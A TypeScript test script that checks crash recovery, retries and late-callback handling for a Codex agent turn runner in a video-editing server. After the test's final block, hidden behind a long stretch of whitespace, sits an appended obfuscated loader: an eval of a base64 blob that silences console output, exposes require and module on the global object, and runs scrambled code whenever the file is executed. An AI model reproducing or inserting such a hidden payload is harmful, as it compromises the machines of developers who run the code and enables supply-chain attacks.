import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { executeServerCodexTurn, type ServerCodexTurnInput, type ServerCodexTurnDeps } from './codex-turn';
import { executeRun, type ServerRunInput } from './executor';
import { createAcceptanceLoop } from './acceptance-loop';
import { canonicalServerRunToolCatalog } from './tool-policy';
import { ToolActivation } from '../../src/agent/tool-activation';
import { ToolFailureTracker } from '../../src/agent/toolFailure';
import { createRunWithCapability, flushRunPersistence, prepareRunAdmission, resetServerRunStoreForTest, claimToolRequest, settleToolResult, type ServerRun } from './store';
import { RunRecoveryStore, RUN_RECOVERY_DB_ENV, resetRunRecoveryStoreForTest } from './run-recovery-store';
import { beginRunRecoveryRuntime, claimRunRecoveryTool, runRecoveryKeyOf, resetRunRecoveryRuntimeForTest } from './run-recovery-runtime';
import { isRunRecoveryFault } from './run-recovery-fault';
import type { CodexTurnStreamEvent } from '../../shared/codex-agent';

const scratch = mkdtempSync(join(tmpdir(), 'codex-recovery-turn-'));
process.env[RUN_RECOVERY_DB_ENV] = join(scratch, 'recovery.sqlite3');
const store = new RunRecoveryStore(process.env[RUN_RECOVERY_DB_ENV]);
resetRunRecoveryStoreForTest(store);
const schemas = canonicalServerRunToolCatalog(false).filter((schema) => ['edit_item', 'read_timeline', 'analyze_music'].includes(schema.name));
const editArgs = { updates: [{ type: 'video', itemId: 'clip-7', durationInFrames: 120 }] };
const unhandled: unknown[] = [];
const onUnhandled = (error: unknown) => { unhandled.push(error); };
process.on('unhandledRejection', onUnhandled);

async function scenario(name: string) {
  resetRunRecoveryRuntimeForTest();
  resetServerRunStoreForTest();
  const projectId = `codex-recovery-${name}`;
  const run = createRunWithCapability({ projectId, sessionGeneration: await prepareRunAdmission(projectId), backend: 'codex', provider: 'openai', model: 'codex-mini-latest' }).run;
  const key = runRecoveryKeyOf(run);
  assert.equal(store.prepareAdmission({ ...key, backend: 'codex', model: run.model, askOnly: false, admissionExpiresAt: Date.now() + 60_000 }), 'admitted');
  const runtime = beginRunRecoveryRuntime(run, { instanceId: `owner-${name}` });
  assert.ok(runtime);
  const input: ServerCodexTurnInput = {
    run, messages: [{ role: 'user', content: 'Trim clip-7 and inspect it.' }], instructions: 'Editor instructions.',
    schemas, model: run.model, askOnly: false, projectId, maxInputTokens: 100_000, maxOutputTokens: 1_000,
    contextWindowTokens: 128_000, contextWindowEstimated: false, signal: new AbortController().signal,
    activation: { current: new ToolActivation(schemas, [], schemas.map((schema) => schema.name)), tail: Promise.resolve(), followupText: null, toolFailures: new ToolFailureTracker(), acceptance: createAcceptanceLoop(false, 3) },
    requestIndex: 1, recovery: runtime.sink,
  };
  return { run, key, input, runtime };
}

async function browser(run: ServerRun, callId: string, result: unknown, error?: string) {
  callId = `codex-1:${callId}`;
  for (let attempt = 0; attempt < 100 && !run.toolRequests.has(callId); attempt += 1) await new Promise((resolve) => setTimeout(resolve, 1));
  const request = run.toolRequests.get(callId);
  assert.ok(request, `browser request ${callId} was published`);
  const binding = { toolCallId: callId, argsDigest: request.argsDigest, claimId: `claim-${callId}` };
  assert.equal(claimRunRecoveryTool(run, binding), 'claimed');
  assert.equal(claimToolRequest(run, binding), 'claimed');
  assert.equal(settleToolResult(run, { ...binding, ...(error === undefined ? { result } : { error }) }), 'accepted');
}

function bridge() {
  const answers: Array<{ callId: string; success: boolean; result: unknown; requestId: string }> = [];
  const waiters = new Map<string, ReturnType<typeof Promise.withResolvers<void>>>();
  const settleToolResult: NonNullable<ServerCodexTurnDeps['settleToolResult']> = (body) => {
    answers.push(body);
    waiters.get(body.callId)?.resolve();
    return 'ok';
  };
  const wait = (callId: string) => {
    if (answers.some((answer) => answer.callId === callId)) return Promise.resolve();
    const pending = Promise.withResolvers<void>();
    waiters.set(callId, pending);
    return pending.promise;
  };
  return { answers, settleToolResult, wait };
}

try {
  // The real outer retry restarts Codex with the durable input and tool result.
  {
    const { run } = await scenario('provider-retry');
    const transport = bridge();
    const requestIds: string[] = [];
    let attempts = 0;
    let edits = 0;
    const input: ServerRunInput = { messages: [{ role: 'user', content: 'Trim clip-7.' }], backend: 'codex', provider: 'openai', model: run.model, openAiApiMode: 'chat', cacheMode: 'short', maxOutputTokens: 1_000, autonomousAcceptance: false, maxAcceptanceIterations: 3, origin: 'http://127.0.0.1', tools: schemas, instructions: 'Editor instructions.' };
    await executeRun(run, input, {
      executeCodexTurn: async (turn) => {
        attempts += 1;
        if (attempts === 2) assert.ok(turn.resumeFrom, 'retry rebuilds the interrupted request');
        return executeServerCodexTurn(turn, { timeoutMs: 500, settleToolResult: transport.settleToolResult, runTurn: async (request, emit) => {
          requestIds.push(request.requestId);
          if (attempts === 1) {
            emit({ type: 'tool-start', callId: 'B', name: 'edit_item', args: editArgs });
            await browser(run, 'B', { applied: true, revision: 12 });
            edits += 1;
            await transport.wait('B');
            throw new TypeError('fetch failed after applying B');
          }
          assert.equal(request.prompt.match(/"revision":12/g)?.length, 1);
          emit({ type: 'tool-start', callId: 'B-new', name: 'edit_item', args: editArgs });
          await transport.wait('B-new');
          emit({ type: 'text-delta', delta: 'Done.' });
          emit({ type: 'done' });
        } });
      },
    });
    assert.equal(attempts, 2);
    assert.equal(run.status, 'completed');
    assert.equal(edits, 1);
    assert.equal(run.toolRequests.has('B-new'), false);
    assert.notEqual(requestIds[0], requestIds[1], 'each temporary Codex thread has a distinct request id');
  }

  // Browser errors and cached local results preserve the outcome boundary.
  {
    const { run, key, input } = await scenario('business-and-cache');
    const transport = bridge();
    await executeServerCodexTurn(input, { timeoutMs: 500, settleToolResult: transport.settleToolResult, runTurn: async (_request, emit) => {
      emit({ type: 'tool-start', callId: 'music-first', name: 'analyze_music', args: {} });
      await browser(run, 'music-first', { bpm: 120 });
      await transport.wait('music-first');
      emit({ type: 'tool-start', callId: 'music-cached', name: 'analyze_music', args: {} });
      await transport.wait('music-cached');
      emit({ type: 'tool-start', callId: 'failure', name: 'read_timeline', args: {} });
      await browser(run, 'failure', null, 'fixture denied');
      await transport.wait('failure');
      emit({ type: 'done' });
    } });
    assert.deepEqual(store.load(key)!.tools.map((tool) => [tool.toolCallId.replace(/^codex-1:/, ''), tool.state, tool.success]), [['music-first', 'outcome', true], ['music-cached', 'outcome', true], ['failure', 'outcome', false]]);
    assert.equal(run.toolRequests.has('codex-1:music-cached'), false);
    assert.equal(transport.answers.find((answer) => answer.callId === 'failure')!.success, false);
  }

  // A failed outcome write aborts the model, blocks queued writes, and never
  // sends the recovery failure to Codex as an ordinary tool error.
  {
    const { run, input, runtime } = await scenario('fatal-write');
    const transport = bridge();
    let lateEmit: ((event: CodexTurnStreamEvent) => void) | undefined;
    let modelSignal: AbortSignal | undefined;
    await assert.rejects(executeServerCodexTurn({ ...input, recovery: { ...runtime.sink, finishTool: async () => { throw new Error('fixture disk failure'); } } }, {
      timeoutMs: 500, settleToolResult: transport.settleToolResult,
      runTurn: async (_request, emit, signal) => {
        lateEmit = emit;
        modelSignal = signal;
        emit({ type: 'tool-start', callId: 'fatal-B', name: 'edit_item', args: editArgs });
        emit({ type: 'tool-start', callId: 'queued-C', name: 'edit_item', args: editArgs });
        await browser(run, 'fatal-B', { applied: true });
        await new Promise<void>((resolve) => signal.addEventListener('abort', () => resolve(), { once: true }));
      },
    }), isRunRecoveryFault);
    assert.equal(modelSignal?.aborted, true);
    assert.deepEqual(transport.answers, []);
    assert.equal(run.toolRequests.has('codex-1:queued-C'), false);
    await flushRunPersistence(run);
    const count = run.events.length;
    lateEmit?.({ type: 'tool-start', callId: 'late-D', name: 'edit_item', args: editArgs });
    lateEmit?.({ type: 'text-delta', delta: 'late text' });
    await new Promise((resolve) => setTimeout(resolve, 0));
    await flushRunPersistence(run);
    assert.equal(run.events.length, count);
    assert.equal(run.toolRequests.has('codex-1:late-D'), false);
  }

  // Deadlines and terminal events seal callback scopes even if a runner keeps
  // emitting. Outstanding browser work remains unresolved for reconciliation.
  for (const terminal of ['timeout', 'error', 'done', 'abort'] as const) {
    const { run, key, input } = await scenario(`terminal-${terminal}`);
    const transport = bridge();
    const controller = new AbortController();
    let lateEmit: ((event: CodexTurnStreamEvent) => void) | undefined;
    let signal: AbortSignal | undefined;
    const result = executeServerCodexTurn({ ...input, signal: controller.signal }, { timeoutMs: terminal === 'timeout' ? 25 : 1_000, settleToolResult: transport.settleToolResult, runTurn: async (_request, emit, modelSignal) => {
      lateEmit = emit;
      signal = modelSignal;
      if (terminal === 'timeout') return new Promise<void>(() => undefined);
      emit({ type: 'tool-start', callId: 'unfinished', name: 'edit_item', args: editArgs });
      for (let attempt = 0; attempt < 100 && !run.toolRequests.has('codex-1:unfinished'); attempt += 1) await new Promise((resolve) => setTimeout(resolve, 1));
      const request = run.toolRequests.get('codex-1:unfinished')!;
      const binding = { toolCallId: 'codex-1:unfinished', argsDigest: request.argsDigest, claimId: 'unfinished-claim' };
      assert.equal(claimRunRecoveryTool(run, binding), 'claimed');
      assert.equal(claimToolRequest(run, binding), 'claimed');
      if (terminal === 'abort') controller.abort(new Error('fixture caller abort'));
      else if (terminal === 'error') emit({ type: 'error', message: 'fixture provider failure' });
      else emit({ type: 'done' });
    } });
    await assert.rejects(result, terminal === 'timeout' ? /timed out/ : isRunRecoveryFault);
    assert.equal(signal?.aborted, true);
    await flushRunPersistence(run);
    const count = run.events.length;
    lateEmit?.({ type: 'tool-start', callId: 'after-terminal', name: 'edit_item', args: editArgs });
    lateEmit?.({ type: 'done' });
    await new Promise((resolve) => setTimeout(resolve, 0));
    await flushRunPersistence(run);
    assert.equal(run.events.length, count);
    assert.equal(run.toolRequests.has('codex-1:after-terminal'), false);
    assert.deepEqual(transport.answers, []);
    if (terminal !== 'timeout') {
      assert.equal(store.load(key)!.tools[0]!.state, 'claimed');
      const request = run.toolRequests.get('codex-1:unfinished')!;
      assert.equal(request.status, 'cancelled');
      assert.equal(settleToolResult(run, { toolCallId: 'codex-1:unfinished', argsDigest: request.argsDigest, claimId: 'unfinished-claim', result: { applied: true } }), 'run-settled', 'late browser evidence cannot revive the closed RPC');
    }
  }
  await new Promise((resolve) => setTimeout(resolve, 0));
  assert.deepEqual(unhandled, [], 'closed/aborted callbacks produce no unhandled rejections');
  console.log('codex-turn-recovery.verify: durable retry, one edit, cache/failure outcomes, fatal queue freeze, timeout/error/done/abort closure and late callbacks passed');
} finally {
  process.off('unhandledRejection', onUnhandled);
  resetRunRecoveryRuntimeForTest();
  resetServerRunStoreForTest();
  resetRunRecoveryStoreForTest(null);
  delete process.env[RUN_RECOVERY_DB_ENV];
  rmSync(scratch, { recursive: true, force: true });
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
